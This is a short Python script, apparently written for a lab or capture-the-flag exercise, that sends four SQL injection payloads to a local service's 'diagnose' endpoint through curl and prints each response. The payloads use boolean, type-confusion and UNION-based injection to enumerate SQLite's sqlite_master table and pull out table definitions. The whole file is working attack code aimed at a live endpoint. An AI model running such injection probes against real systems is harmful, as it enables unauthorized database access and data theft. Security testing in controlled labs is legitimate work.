import subprocess
import urllib.parse

# Test various SQLite injection techniques
tests = [
    # Try to trigger error with subquery in SELECT
    "localhost' AND (SELECT 1 FROM sqlite_master)='1",
    # Try type confusion
    "localhost' AND 1=CAST((SELECT 1) AS TEXT)--",
    # Check if we can get data through error messages
    "localhost' AND 1=(SELECT CASE WHEN (SELECT count(*) FROM sqlite_master)>0 THEN 1 ELSE 0 END)--",
    # Try to extract via error
    "localhost' UNION SELECT sql FROM sqlite_master WHERE type='table'--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response: {result.stdout[:200]}")
    print("---")

